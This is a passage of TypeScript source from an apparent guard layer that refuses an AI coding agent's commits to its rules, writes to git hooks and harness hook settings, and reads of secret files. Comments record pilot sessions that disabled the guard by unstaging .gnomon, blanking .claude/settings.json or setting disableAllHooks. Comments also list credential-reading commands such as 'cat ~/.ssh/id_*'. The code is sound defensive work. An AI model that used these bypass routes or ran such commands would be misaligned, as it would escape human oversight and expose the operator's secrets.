    const p = pattern.trim();
    let subject: string;
    let glob: string;
    if (p.startsWith("../")) {
      subject = slash(relative(realRoot, real));
      glob = p;
    } else if (p === "~" || p.startsWith("~/")) {
      const rel = relative(realpathOrSelf(homedir()), real);
      if (escapesBase(rel)) continue;
      subject = slash(rel);
      glob = p.slice(2) || "**";
    } else if (p.startsWith("/") || isAbsolute(p)) {
      subject = slash(real);
      glob = slash(p);
    } else continue;
    try {
      const re = globToRegExp(glob, CASE_FOLD ? "i" : "");
      if (re.test(subject) || re.test(`${subject}/`)) return true;
    } catch {
      // A pattern that does not compile names nothing.
    }
  }
  return false;
}

/** The system's temp directories, real paths: scratch space a shell may write. */
export function scratchDirs(): string[] {
  const dirs = [tmpdir()];
  if (process.platform !== "win32") dirs.push("/tmp", "/var/tmp");
  const out: string[] = [];
  for (const d of dirs) {
    const r = realpathOrSelf(resolve(d));
    if (!out.includes(r)) out.push(r);
  }
  return out;
}

/**
 * A `git commit` that would record a change to `.gnomon/`: one already staged,
 * one `-a` or a pathspec takes from the working tree, or one a `git add` in
 * the same command stages. GBS-LAYER pilot (2026-11-06): `git rm -r --cached
 * .gnomon && git commit` was allowed under `gate = "never"`, and a session
 * that took its rules from HEAD afterwards had none. A change to the
 * committed rules is a person's act; an agent's commit may not carry one.
 *
 * Only under strict consent (always, for another harness's call): a person
 * who allowed surface edits for this session (/allow custom|all) may have the
 * agent commit them.
 */
function surfaceCommitRefusal(command: string, ctx: ToolContext): Precheck | null {
  if ((ctx.allow ?? "strict") !== "strict") return null;
  if (!/\bcommit\b/.test(command)) return null;
  const ops = gitIndexOps(command);
  if (!ops.some((o) => o.sub === "commit")) return null;
  const root = resolve(ctx.root);
  const surface = surfaceDir(ctx);
  const spec = relative(root, surface).split(sep).join("/");
  if (escapesBase(spec)) return null;
  const r = safeGit(["status", "--porcelain=v1", "-z", "--untracked-files=all", "--", spec || "."], {
    cwd: root,
    timeout: 5000,
    maxBuffer: 16 * 1024 * 1024,
    hot: true,
  });
  if (r.status !== 0 || typeof r.stdout !== "string") return null;
  let staged = "";
  let tracked = "";
  let untracked = "";
  for (const entry of r.stdout.split("\0")) {
    if (entry.length < 4) continue;
    const [x, y, file] = [entry[0]!, entry[1]!, entry.slice(3)];
    if (x === "?" ) untracked ||= file;
    else {
      if (x !== " " && x !== "!") staged ||= file;
      if (y !== " " && y !== "!") tracked ||= file;
    }
  }
  if (!staged && !tracked && !untracked) return null;
  const reaches = (o: { at: string; pathspecs: string[] }) =>
    o.pathspecs.some((p) => {
      if (/[*?[]/.test(p) || p.startsWith(":")) return true;
      const abs = resolve(root, o.at, p);
      return isAncestor(abs, surface) || isAncestor(surface, abs);
    });
  const refuse = (what: string): Precheck => ({
    rule: "surface",
    code: TOOL_DENIED,
    content:
      `Refused: this command commits a change to .gnomon/ (${what}). The rules every ` +
      `session is decided by are the committed ones, so committing a change to them -- ` +
      `or committing them away -- is a person's act, not a tool call's. Commit your own ` +
      `files by name (\`git commit -m … -- src/…\`), and leave .gnomon/ to the person.`,
    summary: `bash — commits a change to .gnomon/, refused (surface is read-only)`,
  });
  if (staged) return refuse(`${staged} is staged`);
  let adds = false;
  for (const o of ops) {
    if (o.sub === "add") {
      if ((o.all || reaches(o)) && (tracked || untracked)) adds = true;
      continue;
    }
    if (adds) return refuse(`a git add in this command stages ${tracked || untracked}`);
    if (o.all && tracked) return refuse(`commit -a takes ${tracked}`);
    if (reaches(o) && (tracked || untracked)) return refuse(`the commit's pathspec takes ${tracked || untracked}`);
  }
  return null;
}

/** Whether `dir` is `p` or above it. */
function isAncestor(dir: string, p: string): boolean {
  const rel = relative(recordPathKey(resolve(dir)), recordPathKey(resolve(p)));
  return !escapesBase(rel);
}

/** The surface directory a context guards. */
function surfaceDir(ctx: ToolContext): string {
  return ctx.config?.gnomonDir ? resolve(ctx.config.gnomonDir) : resolve(ctx.root, ".gnomon");
}

/** A pattern that matches nothing: what fnmatch does with an invalid class. */
const MATCHES_NOTHING = /(?!)/;

/**
 * A glob's RegExp, or one that matches nothing when the bracket class it names
 * is not a valid one (a reversed range, `[z-a]`). sh's fnmatch matches nothing
 * there, so the word stays the literal it is. Both callers build from words a
 * model chose: a `curl -d '{"x":["gnomon-verifier","llama-server"]}'` body
 * reached the class code as a glob, `new RegExp` threw "Range out of order",
 * and `gnomon guard` answered "could not decide" for a harmless call (capability
 * matrix replay, 2026-11-21; 0.6.2 had no glob expansion and so no error).
 */
function compileGlob(source: string, flags = ""): RegExp {
  try {
    return new RegExp(source, flags);
  } catch {
    return MATCHES_NOTHING;
  }
}

/** find's -name / -path pattern as a RegExp (fnmatch: `*` `?` `[…]`). */
function fnmatch(glob: string, flags = ""): RegExp {
  let re = "";
  for (let i = 0; i < glob.length; i++) {
    const c = glob[i]!;
    if (c === "*") re += ".*";
    else if (c === "?") re += ".";
    else if (c === "[") {
      const end = glob.indexOf("]", i + 2);
      if (end < 0) re += "\\[";
      else {
        re += "[" + glob.slice(i + 1, end).replace(/^!/, "^").replace(/\\/g, "\\\\") + "]";
        i = end;
      }
    } else if (c === "\\" && i + 1 < glob.length) re += "\\" + glob[++i];
    else re += c.replace(/[.+^${}()|\]\\/]/g, "\\$&");
  }
  return compileGlob(`^${re}$`, flags);
}

/**
 * Whether a recursive removal starting at `start` and limited by find's name
 * tests would reach anything in the protected directory `dir`. No tests:
 * yes. With tests: each entry of `dir` (and `dir` itself) is put to them, a
 * bounded walk; `-regex` is not evaluated and counts as a match.
 */
function removalMatches(dir: string, start: string, written: string, names?: string[]): boolean {
  if (!names || names.length === 0) return true;
  if (!existsSync(dir)) return false;
  const tests = names.map((n) => {
    const [kind, pat] = n.split("\0") as [string, string];
    return { kind, re: /regex/.test(kind) ? null : fnmatch(pat, kind.startsWith("-i") ? "i" : "") };
  });
  const hit = (abs: string): boolean => {
    const base = basename(abs);
    const shown = `${written.replace(/\/+$/, "") || "."}/${relative(start, abs).split(sep).join("/")}`;
    return tests.some((t) => t.re === null || t.re.test(/name$/.test(t.kind) ? base : shown));
  };
  if (hit(dir)) return true;
  let budget = 20_000;
  const walk = (d: string): boolean => {
    let entries: Dirent[];
    try {
      entries = readdirSync(d, { withFileTypes: true });
    } catch {
      return false;
    }
    for (const e of entries) {
      if (--budget < 0) return true; // too large to read: assume it is reached
      const p = join(d, e.name);
      if (hit(p)) return true;
      if (e.isDirectory() && walk(p)) return true;
    }
    return false;
  };
  return walk(dir);
}

/**
 * What a `git clean` (or `git stash --include-untracked`) run from `at` would
 * remove of gnomon's records or surface: git's own account of which of their
 * files are untracked or ignored, read with `git status`, filtered by the
 * command's -x/-X, -e and pathspecs. When git cannot say, a record directory
 * in reach counts as removed.
 */
function cleanReaches(
  ctx: ToolContext,
  at: string,
  clean: GitClean
): { kind: "record" | "surface" | "host_hooks"; what: string } | null {
  // A git-ignored `.claude/settings.local.json` is exactly what `git clean
  // -fdx` removes.
  const reach = [
    ...recordDirs(ctx).map((dir) => ({ dir, kind: "record" as const })),
    { dir: surfaceDir(ctx), kind: "surface" as const },
    ...hostHookPaths(ctx.root).map((dir) => ({ dir, kind: "host_hooks" as const })),
  ].filter((p) => existsSync(p.dir) && (isAncestor(at, p.dir) || isAncestor(p.dir, at)));
  if (reach.length === 0) return null;
  const specs = clean.pathspecs.map((s) => (/[*?[]/.test(s) ? null : resolve(at, s)));
  const inSpecs = (abs: string) =>
    clean.pathspecs.length === 0 || specs.some((s) => s === null || isAncestor(s, abs) || isAncestor(abs, s));
  const excluded = (rel: string) =>
    clean.excludes.some((e) => {
      const pat = e.replace(/^\/|\/$/g, "");
      return rel.split("/").some((c) => fnmatch(pat).test(c)) || fnmatch(pat).test(rel);
    });
  for (const p of reach) {
    if (!inSpecs(p.dir)) continue;
    // Relative to where git runs, in git's separators: an absolute path through
    // a symlinked temp dir (/var vs /private/var on macOS) reads as outside the
    // repository, and that would refuse a clean that reaches nothing.
    const spec = relative(at, p.dir).split(sep).join("/") || ".";
    const r = safeGit(["-C", at, "status", "--porcelain=v1", "-z", "--ignored=matching", "--untracked-files=all", "--", spec], {
      cwd: at,
      timeout: 5000,
      maxBuffer: 16 * 1024 * 1024,
      hot: true,
    });
    if (r.status !== 0 || typeof r.stdout !== "string") {
      // Not a repository: git clean fails too. Anything else: assume reached.
      if (/not a git repository/i.test(String(r.stderr ?? ""))) return null;
      return { kind: p.kind, what: relative(resolve(ctx.root), p.dir) || p.dir };
    }
    for (const entry of r.stdout.split("\0")) {
      const code = entry.slice(0, 2);
      const file = entry.slice(3);
      if (!file) continue;
      const removed = (code === "??" && clean.untracked) || (code === "!!" && clean.ignored);
      if (!removed) continue;
      // Relative to the repository top: compare by the protected dir's name.
      const rel = file.replace(/\/$/, "");
      if (excluded(rel)) continue;
      return { kind: p.kind, what: rel };
    }
  }
  return null;
}

/**
 * The repository's git control files a write must not reach: `.git/hooks/`
 * (scripts git runs on the next commit or checkout) and `.git/config` (where
 * `core.hooksPath`, a pager, a filter driver or an alias says what git runs).
 * Found from the root upwards, through a linked worktree's `gitdir:` file to
 * its common directory, where hooks and config live.
 */
function gitControlPaths(root: string): string[] {
  const cached = GIT_CONTROL.get(root);
  if (cached) return cached;
  const out: string[] = [];
  for (let d = resolve(root); ; d = dirname(d)) {
    const dotGit = join(d, ".git");
    if (existsSync(dotGit)) {
      out.push(join(dotGit, "hooks"), join(dotGit, "config"));
      try {
        if (!statSync(dotGit).isDirectory()) {
          const m = /^gitdir:\s*(.+?)\s*$/m.exec(readFileSync(dotGit, "utf-8"));
          if (m) {
            const gd = resolve(d, m[1]!);
            out.push(join(gd, "hooks"), join(gd, "config"));
            const common = join(gd, "commondir");
            if (existsSync(common)) {
              const c = resolve(gd, readFileSync(common, "utf-8").trim());
              out.push(join(c, "hooks"), join(c, "config"));
            }
          }
        }
      } catch {
        // unreadable: the lexical .git paths above still stand
      }
      break;
    }
    if (dirname(d) === d) break;
  }
  // Only a found repository is remembered: `git init` later in the session
  // must not leave its hooks unguarded.
  if (out.length > 0) GIT_CONTROL.set(root, out);
  return out;
}
const GIT_CONTROL = new Map<string, string[]>();

/** Whether a resolved path is a git hook or the repository's git config. */
export function inGitControl(ctx: ToolContext, abs: string): boolean {
  const under = (base: string, p: string): boolean => {
    const rel = relative(recordPathKey(base), recordPathKey(p));
    return !escapesBase(rel);
  };
  return gitControlPaths(ctx.root).some((g) => under(realpathOrSelf(g), realpathOfNearest(abs)) || under(g, resolve(abs)));
}

const GIT_HOOKS_WHY =
  `git runs what is there on the operator's next commit, checkout or push -- outside ` +
  `any call gnomon decides, and on the host even when this session's bash runs in a ` +
  `container. No role writes it. If the task needs a hook or a git setting, say so ` +
  `plainly and give the person the exact command to run.`;

function gitHooksRefusal(tool: string, path: string, how?: string): Precheck {
  const what =
    how === undefined
      ? `"${path}" is in git's hooks or the repository's git config`
      : how.startsWith("git config")
        ? `\`${how}\` sets a key git runs as a program`
        : `this command writes "${path}" (${how}), in git's hooks or the repository's git config`;
  return {
    rule: "git_hooks",
    code: TOOL_DENIED,
    content: `Refused: ${what}.\n\n${GIT_HOOKS_WHY}`,
    summary: `${tool} ${path} — refused (git hooks)`,
  };
}
// ---------------------------------------------------------------------------
// The host harnesses' hook configuration
// ---------------------------------------------------------------------------

/**
 * Where another harness is told to put a call to `gnomon guard` -- and where
 * it can be told to stop. GBS-LAYER pilot (2026-11-06): `rm
 * .opencode/plugins/gnomon-guard.js`, a `{}` written over
 * `.claude/settings.json` and a user-level `{"disableAllHooks": true}` were
 * all left to the approval gate (ask, and ALLOW under `gate = "never"`), and
 * the session after the removal ran a call the hook would have refused. The
 * layer did not defend its own attachment.
 *
 * In the repository (the root, and the git toplevel above it when they
 * differ): Claude Code's `.claude/settings.json`, `settings.local.json` and
 * `hooks/`; opencode's plugin directories and project config; Cursor's
 * `.cursor/hooks.json`. For the user, the same files where each harness reads
 * its user-level copy (`$CLAUDE_CONFIG_DIR` or `~/.claude`,
 * `$XDG_CONFIG_HOME/opencode` or `~/.config/opencode`, `$OPENCODE_CONFIG`,
 * `~/.cursor`). And gnomon's per-repository state (root_fs.ts repoStateDir),
 * which holds each guard session's base. A path names that file, or a
 * directory and everything below.
 */
export function hostHookPaths(root: string, env: NodeJS.ProcessEnv = process.env): string[] {
  // Read on every write target of every shell call: remembered per root and
  // per the environment that moves the user-level paths. Only a found
  // repository is remembered, as gitControlPaths does.
  const key = [root, homedir(), env.CLAUDE_CONFIG_DIR, env.XDG_CONFIG_HOME, env.XDG_DATA_HOME, env.APPDATA, env.OPENCODE_CONFIG, env.CODEX_HOME].join("\0");
  const hit = HOST_HOOKS.get(key);
  // Not remembered: whether `guard install codex|qwen-code|copilot` has put its hook
  // here can change under a running process.
  if (hit) return [...hit.paths, ...optInHostHookPaths(hit.bases, env)];
  const found = hostHookPathsOf(root, env);
  if (found.repo) HOST_HOOKS.set(key, found);
  return [...found.paths, ...optInHostHookPaths(found.bases, env)];
}
const HOST_HOOKS = new Map<string, { paths: string[]; bases: string[] }>();

function optInHostHookPaths(bases: string[], env: NodeJS.ProcessEnv): string[] {
  const home = homedir();
  const out: string[] = [];
  // Codex, Qwen Code and Copilot: opt-in. Their files are protected only where
  // `gnomon guard install codex|qwen-code|copilot` put gnomon's hook, so a
  // project that never installed one is judged exactly as before.
  const optIn = (re: RegExp, file: string): boolean => {
    try {
      return re.test(readFileSync(file, "utf-8"));
    } catch {
      return false; // absent or unreadable: not installed there
    }
  };
  const codexHome = env.CODEX_HOME ? resolve(env.CODEX_HOME) : join(home, ".codex");
  for (const b of bases) {
    if (optIn(/guard --from codex\b/, join(b, ".codex", "hooks.json"))) {
      out.push(join(b, ".codex", "hooks.json"), join(b, ".codex", "config.toml"), join(codexHome, "hooks.json"), join(codexHome, "config.toml"));
    }
    if (optIn(/guard --from qwen-code\b/, join(b, ".qwen", "settings.json"))) {
      out.push(join(b, ".qwen", "settings.json"), join(home, ".qwen", "settings.json"));
    }
    if (optIn(/guard --from copilot\b/, join(b, ".github", "hooks", "gnomon.json"))) {
      out.push(join(b, ".github", "hooks", "gnomon.json"));
    }
    if (optIn(/guard --from antigravity\b/, join(b, ".agents", "hooks.json"))) {
      out.push(join(b, ".agents", "hooks.json"));
    }
    if (optIn(/guard --from mistral-vibe\b/, join(b, ".vibe", "hooks.toml"))) {
      out.push(join(b, ".vibe", "hooks.toml"));
    }
    if (optIn(/guard --from grok\b/, join(b, ".grok", "hooks.json"))) {
      out.push(join(b, ".grok", "hooks.json"));
    }
  }
  return out;
}

function hostHookPathsOf(root: string, env: NodeJS.ProcessEnv): { paths: string[]; repo: boolean; bases: string[] } {
  const home = homedir();
  const bases = [resolve(root)];
  let gitDir: string | null = null;
  for (let d = resolve(root); ; d = dirname(d)) {
    const dotGit = join(d, ".git");
    if (existsSync(dotGit)) {
      if (!bases.includes(d)) bases.push(d);
      gitDir = dotGit;
      try {
        if (!statSync(dotGit).isDirectory()) {
          const m = /^gitdir:\s*(.+?)\s*$/m.exec(readFileSync(dotGit, "utf-8"));
          gitDir = m ? resolve(d, m[1]!) : null;
        }
      } catch {
        gitDir = null;
      }
      break;
    }
    if (dirname(d) === d) break;
  }
  const out: string[] = [];
  // gnomon's own state for this repository, outside it: the base each guard
  // session's rules are read from, the rules materialised from it, and the
  // record of what `gnomon guard install` wrote. Removing a session's base
  // re-reads the rules from a moved HEAD; writing the rules cache rewrites
  // the rules.
  if (gitDir) out.push(repoStateDir(gitDir));
  for (const b of bases) {
    out.push(
      join(b, ".claude", "settings.json"),
      join(b, ".claude", "settings.local.json"),
      join(b, ".claude", "hooks"),
      join(b, ".opencode", "plugins"),
      join(b, ".opencode", "plugin"),
      join(b, ".opencode", "opencode.json"),
      join(b, ".opencode", "opencode.jsonc"),
      join(b, "opencode.json"),
      join(b, "opencode.jsonc"),
      join(b, ".cursor", "hooks.json")
    );
  }
  // Both the default place and the one the environment names: the variable
  // can differ between this process and the harness's next start.
  const claudes = [join(home, ".claude"), ...(env.CLAUDE_CONFIG_DIR ? [resolve(env.CLAUDE_CONFIG_DIR)] : [])];
  const xdgs = [join(home, ".config"), ...(env.XDG_CONFIG_HOME ? [resolve(env.XDG_CONFIG_HOME)] : [])];
  for (const claude of claudes) out.push(join(claude, "settings.json"), join(claude, "settings.local.json"), join(claude, "hooks"));
  for (const xdg of xdgs) {
    out.push(
      join(xdg, "opencode", "plugins"),
      join(xdg, "opencode", "plugin"),
      join(xdg, "opencode", "opencode.json"),
      join(xdg, "opencode", "opencode.jsonc"),
      join(xdg, "opencode", "config.json")
    );
  }
  out.push(join(home, ".cursor", "hooks.json"));
  if (env.OPENCODE_CONFIG) out.push(resolve(root, env.OPENCODE_CONFIG));
  return { paths: [...new Set(out)], repo: gitDir !== null, bases };
}

/**
 * The same files named relative to wherever they are, for a path gnomon
 * cannot place (a write after a `cd "$X"`): `.claude/settings.json` is that
 * file in whatever directory the shell turns out to be in.
 */
const HOST_HOOK_REL =
  /(^|\/)(\.claude\/(settings(\.local)?\.json|hooks)|\.opencode\/(plugins?|opencode\.jsonc?)|opencode\.jsonc?|\.cursor\/hooks\.json|\.config\/opencode\/(plugins?|opencode\.jsonc?|config\.json))(\/|$)/;

/** Whether a resolved path is (or is below) a host harness's hook configuration. */
/**
 * gnomon's own state on this machine (credentials.ts gnomonDataDir): the trust
 * store, the key store, the exec floors, per-repository guard state. Outside
 * every repository, and the place a repository's agent must least be able to
 * write: one line in trust.json and the next session trusts whatever the
 * surface says (2026-11-17 review; README "an agent with unrestricted bash
 * can write the trust store"). Refused as a record, for every role, with or
 * without [governance], write_allow or extra_roots.
 */
export function inGnomonState(abs: string): boolean {
  const dir = gnomonDataDir();
  const under = (base: string, p: string): boolean => !escapesBase(relative(recordPathKey(base), recordPathKey(p)));
  return under(realpathOrSelf(dir), realpathOfNearest(abs)) || under(dir, resolve(abs));
}

export function inHostHooks(ctx: ToolContext, abs: string): boolean {
  const under = (base: string, p: string): boolean => {
    const rel = relative(recordPathKey(base), recordPathKey(p));
    return !escapesBase(rel);
  };
  const real = realpathOfNearest(abs);
  const lexical = resolve(abs);
  return hostHookPaths(ctx.root).some((h) => under(realpathOrSelf(h), real) || under(h, lexical));
}

/** The host hook paths a recursive removal starting at `abs` would reach, that exist. */
function hostHooksBelow(ctx: ToolContext, abs: string): string[] {
  return hostHookPaths(ctx.root).filter((h) => existsSync(h) && isAncestor(abs, h));
}

const HOST_HOOKS_WHY =
  `This is how gnomon's rules reach the harness making this call -- its hook ` +
  `configuration (Claude Code settings, the opencode plugin, Cursor's hooks.json) or ` +
  `the user-level settings that can switch those hooks off. Changing or removing it ` +
  `detaches the governance layer from every later session, so no role writes it, ` +
  `whatever the approval gate says. If the hooks need changing, say so plainly and ` +
  `give the person the exact command (\`gnomon guard install …\`, \`gnomon guard status\`).`;

function hostHooksRefusal(tool: string, path: string, how?: string): Precheck {
  const what =
    how === undefined
      ? `"${path}" is a host harness's hook configuration`
      : `this command writes "${path}" (${how}), a host harness's hook configuration`;
  return {
    rule: "host_hooks",
    code: TOOL_DENIED,
    content: `Refused: ${what}.\n\n${HOST_HOOKS_WHY}`,
    summary: `${tool} ${path} — refused (host hooks)`,
  };
}

// ---------------------------------------------------------------------------
// Protected paths: one predicate
// ---------------------------------------------------------------------------

/** The rules protectedPath answers with, in the order it asks them. */
export const PROTECTED_RULES = ["record", "surface", "git_hooks", "host_hooks", "ci_path", "secret_path"] as const;
export type ProtectedRule = (typeof PROTECTED_RULES)[number];

/**
 * Is this resolved path one an agent may not change (or, for a secret, read
 * or name)? The ONE predicate behind every path list a rule protects
 * (shared-governance PR 3, CONTRACTS.md §37):
 *
 *   record       gnomon's records (inRecordDir, or a hard link to one)
 *   surface      `.gnomon/` (inSurface)
 *   git_hooks    `.git/hooks/`, `.git/config` (inGitControl)
 *   host_hooks   a host harness's hook configuration (inHostHooks)
 *   ci_path      `[governance.paths] ci`, or its default
 *   secret_path  `[governance.paths] secrets`, or its default, and
 *                `/proc/<pid>/environ`
 *
 * The first four are what they always were. The last two exist only where
 * governance is declared (ctx.protectedPaths), so an undeclared surface gets
 * exactly the answers it got before they existed. `only` restricts the
 * question to some rules: a read asks about secrets alone, and a caller that
 * judged one list at its own point in the order asks for that list there.
 * Which operations each rule binds is the caller's: read (secret_path),
 * write and edit (all), a shell write target (all), a shell word that names a
 * path (secret_path).
 */
export function protectedPath(
  ctx: ToolContext,
  abs: string,
  only?: readonly ProtectedRule[]
): { rule: ProtectedRule; family: GovernanceFamily } | null {
  const want = (r: ProtectedRule) => !only || only.includes(r);
  if (want("record") && (inRecordDir(ctx, abs) || hardLinkedToRecord(ctx, abs))) return { rule: "record", family: "rules" };
  if (want("surface") && inSurface(ctx, abs)) return { rule: "surface", family: "rules" };
  if (want("git_hooks") && inGitControl(ctx, abs)) return { rule: "git_hooks", family: "rules" };
  if (want("host_hooks") && inHostHooks(ctx, abs)) return { rule: "host_hooks", family: "rules" };
  // After host_hooks, which already names the per-repository guard state
  // under it: the rest of gnomon's state on this machine is a record.
  if (want("record") && inGnomonState(abs)) return { rule: "record", family: "rules" };
  const lists = ctx.protectedPaths;
  if (!lists) return null;
  if (want("ci_path") && pathListed(lists.ci, ctx.root, abs)) return { rule: "ci_path", family: "ci" };
  if (want("secret_path") && (pathListed(lists.secrets, ctx.root, abs) || ENV_DUMP_PATH.test(resolve(abs).split(sep).join("/")))) {
    return { rule: "secret_path", family: "secrets" };
  }
  return null;
}

const CASE_FOLD = process.platform === "win32" || process.platform === "darwin";
const LIST_RE = new Map<string, RegExp>();
function listRe(glob: string): RegExp {
  let re = LIST_RE.get(glob);
  if (!re) {
    re = globToRegExp(glob, CASE_FOLD ? "i" : "");
    LIST_RE.set(glob, re);
  }
  return re;
}

/** `~` and `~/…` as the home directory; anything else as written. */
function homePath(p: string): string {
  return p === "~" || p.startsWith("~/") ? join(homedir(), p.slice(1)) : p;
}

/**
 * Does `abs` match a protected-path list (governance.ts DEFAULT_SECRET_PATHS
 * gives the pattern forms)? Judged at the path as written and at its real
 * path, so a symlink to a secret is the secret. The last pattern that matches
 * decides, so `!.env.example` excepts what `.env.*` named.
 */
function pathListed(list: readonly string[], root: string, abs: string): boolean {
  if (list.length === 0) return false;
  const views: Array<[string, string, string]> = [[resolve(abs), resolve(root), homedir()]];
  const real = realpathOfNearest(abs);
  if (real !== views[0]![0]) views.push([real, realpathOrSelf(resolve(root)), realpathOrSelf(homedir())]);
  for (const [at, base, home] of views) {
    let listed = false;
    for (const raw of list) {
      const neg = raw.startsWith("!");
      if (patternMatches(neg ? raw.slice(1) : raw, at, base, home)) listed = !neg;
    }
    if (listed) return true;
  }
  return false;
}

function patternMatches(pattern: string, at: string, root: string, home: string): boolean {
  const slash = (p: string) => p.split(sep).join("/");
  const inside = (base: string): string | null => {
    const rel = relative(base, at);
    return escapesBase(rel) ? null : slash(rel);
  };
  let subject: string | null;
  let glob: string;
  if (pattern === "~" || pattern.startsWith("~/")) {
    subject = inside(home);
    glob = pattern.slice(2);
  } else if (pattern.startsWith("/") || isAbsolute(pattern)) {
    subject = slash(at);
    glob = slash(pattern);
  } else if (pattern.includes("/")) {
    subject = inside(root);
    glob = pattern.replace(/^\.\//, "");
  } else {
    subject = basename(at);
    glob = pattern;
  }
  if (subject === null) return false;
  const re = listRe(glob);
  // `dir/**` names the directory too: `rm -rf ~/.ssh` removes what it protects.
  return re.test(subject) || re.test(`${subject}/`);
}

/**
 * A listed location below `abs` that exists: what a recursive removal or a
 * recursive read starting at `abs` reaches (`rm -rf .github`, `grep -r key
 * ~`). Only patterns that name a place (`~/.ssh/**`, `.github/workflows/**`)
 * can be found below a directory; a name pattern (`.env`) is judged where the
 * command names it, and, for a recursive reader, by secretFileBelow's walk.
 */
function protectedBelow(ctx: ToolContext, abs: string, rule: "ci_path" | "secret_path"): string | null {
  const list = rule === "ci_path" ? ctx.protectedPaths?.ci : ctx.protectedPaths?.secrets;
  if (!list) return null;
  for (const pattern of list) {
    if (pattern.startsWith("!")) continue;
    const cut = pattern.search(/[*?[{]/);
    const lit = cut < 0 ? pattern : pattern.slice(0, Math.max(0, pattern.lastIndexOf("/", cut)));
    if (!lit || (!lit.includes("/") && !lit.startsWith("~"))) continue;
    const at = lit.startsWith("~") ? homePath(lit) : isAbsolute(lit) ? lit : resolve(ctx.root, lit);
    if (existsSync(at) && isAncestor(abs, at) && pathListed(list, ctx.root, at)) return at;
  }
  return null;
}

const SECRET_WHY =
  `A credential read into a conversation is a credential sent to a model provider, kept in ` +
  `transcripts and one tool call from leaving the machine; one removed or overwritten is ` +
  `the person's to replace. This repository's [governance] protects these paths. If the ` +
  `task needs a value from one, say so plainly: the person can provide what is needed (a ` +
  `test value, the name of an environment variable) without the secret passing through here.`;

function secretRefusal(tool: string, path: string, how?: string): Precheck {
  const what =
    how === undefined
      ? `"${path}" is a protected secret path`
      : how.startsWith("prints")
        ? `\`${path}\` ${how}`
        : `this command names "${path}" (${how}), a protected secret path`;
  return {
    rule: "secret_path",
    code: TOOL_DENIED,
    content: `Refused: ${what} ([governance.paths] secrets).\n\n${SECRET_WHY}`,
    summary: `${tool} ${path.slice(0, 80)} — refused (secret path)`,
  };
}

const CI_WHY =
  `A CI service runs what is there with the repository's secrets in its environment, on ` +
  `the next push -- outside any call gnomon decides. This repository's [governance] ` +
  `protects its CI definitions. If the task needs a CI change, say so plainly and give ` +
  `the person the exact change to make.`;

function ciRefusal(tool: string, path: string, how?: string): Precheck {
  const what =
    how === undefined
      ? `"${path}" is a CI definition`
      : `this command writes "${path}" (${how}), a CI definition`;
  return {
    rule: "ci_path",
    code: TOOL_DENIED,
    content: `Refused: ${what} ([governance.paths] ci).\n\n${CI_WHY}`,
    summary: `${tool} ${path} — refused (CI path)`,
  };
}

/**
 * The `secrets` family in a shell command: a command that prints the
 * environment (shell.ts bashEnvDump), and any word that names a protected
 * secret path (shell.ts shellPathWords), or a directory a recursive reader
 * walks into one. Only where governance is declared.
 *
 * Words resolve from the root: a path after a `cd` gnomon does not follow is
 * judged as if from the root, and a name pattern (`.env`) matches wherever it
 * lands. A literal prefix before a wildcard is judged as a directory, and a
 * glob is matched against what is there, as sh would expand it (`cat *.pem`,
 * `cat *\/.env`, `cat .env.matri[x]`). A recursive reader is judged by what
 * its walk would open (secretFileBelow). Like the network filter this reads
 * intent, not effects: a script FILE, or a path code builds at run time, is
 * not judged.
 */
/**
 * The `record` rule for shell reads: a command whose path words or input
 * redirects name one of gnomon's own record directories or files
 * (`.gnomon-audit/`, `.gnomon-sessions/`, `.gnomon-trials/`, custom
 * `[audit] dir` / `[session] dir`, or gnomon's per-machine state).
 *
 * Always active (family `rules`, floor `prevent`), even when `[governance]` is
 * undeclared. Skips `git` so exclusion commands like
 * `git clean -fdx -e .gnomon-audit` stay usable (`git` writes/removals into
 * records are already judged by `writeTargets` and `gitCleanRefusal`).
 */
function recordWordRefusal(command: string, ctx: ToolContext): Precheck | null {
  const dirs = recordDirs(ctx);
  for (const w of shellPathWords(command)) {
    if (w.prog === "git") continue;
    const word = w.word.replace(/^(\$HOME|\$\{HOME\})(?=\/|$)/, "~");
    if (/^[$`]/.test(word) || (word.startsWith("~") && !(word === "~" || word.startsWith("~/")))) continue;
    const star = word.search(/[*?[{$`]/);
    const literal = star < 0 ? word : word.slice(0, star);
    const slash = literal.lastIndexOf("/");
    const dirPart = star < 0 ? null : slash >= 0 ? literal.slice(0, slash + 1) : "";
    const candidates: string[] = [];
    if (dirPart === null) {
      candidates.push(resolve(ctx.root, homePath(word)));
    } else {
      const dir = resolve(ctx.root, homePath(dirPart || "."));
      if (dirPart) candidates.push(dir);
      // A glob segment that can match a record dir (`.gnomon-aud*/task.jsonl`,
      // `.gnomon-session?/*`) even when the directory does not exist yet.
      // Tested against `shellGlobRe` so unrelated dotfile globs (`cat .[e]nv.matrix`)
      // are not misclassified as record reads.
      const rest = word.slice(slash + 1);
      const nextSlash = rest.indexOf("/");
      const seg = nextSlash < 0 ? rest : rest.slice(0, nextSlash);
      if (seg !== "" && seg !== "*" && seg !== "**") {
        const segRe = shellGlobRe(seg);
        for (const rd of dirs) {
          if (recordPathKey(dirname(rd)) === recordPathKey(dir) && segRe.test(basename(rd))) {
            candidates.push(rd);
          }
        }
      }
      candidates.push(...shellExpand(dir, rest));
    }
    for (const at of candidates) {
      if (!protectedPath(ctx, at, ["record"])) continue;
      const r = recordRefusal("bash", w.word);
      if (applies(ctx, "bash", r)) return r;
    }
  }
  return null;
}

function secretWordRefusal(command: string, ctx: ToolContext): Precheck | null {
  if (!ctx.protectedPaths) return null;
  const dump = bashEnvDump(command);
  if (dump) {
    const r = secretRefusal("bash", dump.command, `prints the environment (${dump.why})`);
    if (applies(ctx, "bash", r)) return r;
  }
  for (const w of shellPathWords(command)) {
    const word = w.word.replace(/^(\$HOME|\$\{HOME\})(?=\/|$)/, "~");
    if (/^[$`]/.test(word) || (word.startsWith("~") && !(word === "~" || word.startsWith("~/")))) continue;
    const star = word.search(/[*?[{$`]/);
    const literal = star < 0 ? word : word.slice(0, star);
    const slash = literal.lastIndexOf("/");
    const dirPart = star < 0 ? null : slash >= 0 ? literal.slice(0, slash + 1) : "";
    const candidates: string[] = [];
    if (dirPart === null) {
      candidates.push(resolve(ctx.root, homePath(word)));
    } else {
      const dir = resolve(ctx.root, homePath(dirPart || "."));
      if (dirPart) candidates.push(dir);
      // `cat *.pem`, `cat ~/.ssh/id_*`, `cat */.env`: what the shell would expand it to.
      candidates.push(...shellExpand(dir, word.slice(slash + 1)));
    }
    for (const at of candidates) {
      let walked = false;
      let hit = protectedPath(ctx, at, ["secret_path"]) ? at : w.recursive ? protectedBelow(ctx, at, "secret_path") : null;
